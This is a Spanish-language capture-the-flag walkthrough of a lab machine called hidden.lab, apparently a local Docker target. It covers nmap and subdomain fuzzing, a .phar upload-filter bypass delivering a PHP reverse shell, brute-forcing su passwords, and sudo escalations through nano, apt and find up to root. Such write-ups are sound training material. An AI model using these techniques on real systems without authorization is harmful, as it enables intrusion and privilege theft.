<img width="492" alt="image" src="https://github.com/user-attachments/assets/2c5a6dff-aaef-4d80-a5e2-6ae7070b6c8f">


Empezamos realizando un **nmap -p- --open -sS -sC -sV --min-rate 2000 -n -vvv -Pn 172.17.0.2**

<img width="265" alt="image" src="https://github.com/user-attachments/assets/1d24c8d4-ebad-424e-ad56-cac9b2614df4">

intentamos acceder a la página web existente pero nos da un error, con lo que si observamos el escaneo del nmap descubrimos que tenemos que añadirla al archivo **/etc/hosts** ya que indica que el nombre es **http://hidden.lab** así que la añadimos tal cual está 

<img width="110" alt="image" src="https://github.com/user-attachments/assets/7e58f80f-eeee-461e-8a6a-e26e19fa1ea1">
<img width="369" alt="image" src="https://github.com/user-attachments/assets/b4645a2e-fba3-4770-b2e9-9eec4b660536">

Tras añadirla, he realizado un **gobuster dir -u http://hidden.lab -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt  -x php,txt,py,html,zip,md**, donde tras revisar todo no encontramos nada.


<img width="382" alt="image" src="https://github.com/user-attachments/assets/e2a2b038-4d7e-417e-8306-6a8cb086ca00">


tras no ver nada de nada, he realizado un FUZZING **wfuzz -c --hc=404,400,302 --hl=1 -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-110000.txt -H "Host:FUZZ.hidden.lab" -u 172.17.0.2**, descubriendo un subdirectorio **dev**


<img width="467" alt="image" src="https://github.com/user-attachments/assets/bd9cd405-6eb5-49fe-97e3-82c461ff69aa">


Donde añadiremos este subdominio en el archivo **/etc/hosts**


<img width="430" alt="image" src="https://github.com/user-attachments/assets/92b1d449-78bc-4cd6-831a-f8e9608bdb24">


Ahora entraremos y veremos esta pantalla


<img width="677" alt="image" src="https://github.com/user-attachments/assets/8bb7f84c-2efd-4f2a-8e65-c529e19760bd">

Ahora realizaré nuevamente un **gobuster dir -u http://dev.hidden.lab -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt  -x php,txt,py,html,zip,md**, donde descubriremos un directorio **uploads** (que nos servirá para encontrar nuestra reverse shell)


<img width="377" alt="image" src="https://github.com/user-attachments/assets/00c37c89-c611-44ed-a6ec-f1ff2039b04b">


intentamos subir un archivo php pero nos indica que no se puede subir.


<img width="302" alt="image" src="https://github.com/user-attachments/assets/2fc62c38-9091-4dad-b832-bb56af531b04">


tras investigar un poco en google, leo en varios lugares que se puede enmascarar usando la extension **phar**, así que me copio el archivo **php-reverse-shell.php** al escritorio **cp php-reverse-shell.php /home/kali/Desktop/exploit.phar**

<img width="176" alt="image" src="https://github.com/user-attachments/assets/980d4dbd-f642-40e7-b69b-c842fc100b52">
<img width="359" alt="image" src="https://github.com/user-attachments/assets/79ebff97-3d3c-4fa3-8e43-b90ce6898e4e">


Tras ver que se ha subido correctamente, pongo mi kali en escucha con **nc -lvnp 1234**


<img width="179" alt="image" src="https://github.com/user-attachments/assets/425824cc-1b08-45b9-94ed-11fb7e1520ee">


Ahora accedemos a la carpeta **uploads** y ejecutaremos el archivo **exploit.phar** que logré subir para ganar acceso a la máquina


<img width="326" alt="image" src="https://github.com/user-attachments/assets/b133733e-ceb8-4e77-bad1-eddc28f37557">


Tras acceder, efectivamente ganamos el acceso a la máquina.


<img width="479" alt="image" src="https://github.com/user-attachments/assets/702bf2c6-9913-4bf2-8abb-19748f773a75">


Tras hacer el tratamiento de la TTY vemos que somos usuario **www-data** y nos encontramos en la raiz de la maquina


<img width="304" alt="image" src="https://github.com/user-attachments/assets/12792705-7e8e-4f51-94e5-3883456b559b">


Ahora voy a ver que usuarios existen en la máquina. **cd /home/** , **ls**


<img width="158" alt="image" src="https://github.com/user-attachments/assets/c7edc830-1aed-458e-b944-5f50898b9ea4">


hemos descubierto tres usuarios, tras ver que no me sirven ni el comando **curl** ni **wget**, solo me queda intentar subir un diccionario y algun exploit de fuerza bruta, tras mirar por google, encuentro este en github. **https://github.com/Maalfer/Sudo_BruteForce**
Lo descargamos en nuestra kali y lo subimos a través del la ruta **dev.hidden.lab**, primero subiremos el archivo **Linux-Su-Force.sh** y posteriormente el diccionario **unix_passwords.txt**


<img width="265" alt="image" src="https://github.com/user-attachments/assets/fc6e4733-fa1f-4063-a760-66d0ab6afe78">


Le damos permisos al archivo **chmod +x Linux-Su-Force.sh**


<img width="339" alt="image" src="https://github.com/user-attachments/assets/dd265eae-b21e-45ee-9365-b37bc7e08249">


y lo lanzamos de la siguiente manera **./Linux-Su-Force.sh cafetero unix_passwords.txt**, obteniendo de esta forma la contraseña del usuario **cafetero**


<img width="236" alt="image" src="https://github.com/user-attachments/assets/55ddd679-7f5f-48c9-8ff8-8297512f6ae4">


Ahora nos logeamos como el usuario **cafetero**, **su cafetero**


<img width="298" alt="image" src="https://github.com/user-attachments/assets/856316b4-8676-4411-a3f9-484da6b3199e">


intentaremos escalar privilegios con **sudo -l**


<img width="374" alt="image" src="https://github.com/user-attachments/assets/6a4563ec-ce86-4d97-a6e7-ad04e988daa4">


Para escalar privilegios hacemos lo siguiente **su -u john /usr/bin/nano** y nos saldrá una ventana donde seguiremos los pasos que indica GTFOBIN


<img width="146" alt="image" src="https://github.com/user-attachments/assets/bbe96d32-5c22-4dca-b36d-6669b1905cc3">
<img width="378" alt="image" src="https://github.com/user-attachments/assets/8dcf81c1-e1a1-43f0-ad4e-78a862300476">


Y ya seremos el usuario **john**


<img width="229" alt="image" src="https://github.com/user-attachments/assets/1efaf15d-b887-4dc8-a731-984b2e7e656c">


Ahora para escalar nuevamente privilegios hacemos **sudo -l** encontrando que para ser **bobby** debemos explotar el siguiente binario.


<img width="398" alt="image" src="https://github.com/user-attachments/assets/ca58ba9a-5e88-4d6a-a1b2-201130669c34">


Según GTFOBIN tenemos tres formas de hacerlo yo he elegido esta creo que es la mas fácil.


<img width="200" alt="image" src="https://github.com/user-attachments/assets/02753464-f54b-41cc-8d5f-1002e62da658">



Para escalar privilegios como **bobby** debemos hacer lo siguiente **sudo -u bobby /usr/bin/apt changelog apt**
nos saldrá un texto de información donde debemos de realizar a mano lo siguiente **!/bin/bash** y le damos a **enter**


<img width="139" alt="image" src="https://github.com/user-attachments/assets/493f4c2b-1251-4c19-b963-7a7a40e10a25">


Ya somos usuario **bobby** volveremos a ejecutar un **sudo -l**


<img width="392" alt="image" src="https://github.com/user-attachments/assets/feb11e24-2b43-4b19-80bb-3c864e3d1c9f">


Para ser **root** ejecutaremos el siguiente comando **sudo -u root /usr/bin/find  . -exec /bin/sh \; -quit** 


<img width="384" alt="image" src="https://github.com/user-attachments/assets/4c845795-26d6-4414-b471-6f39b6d98215">


















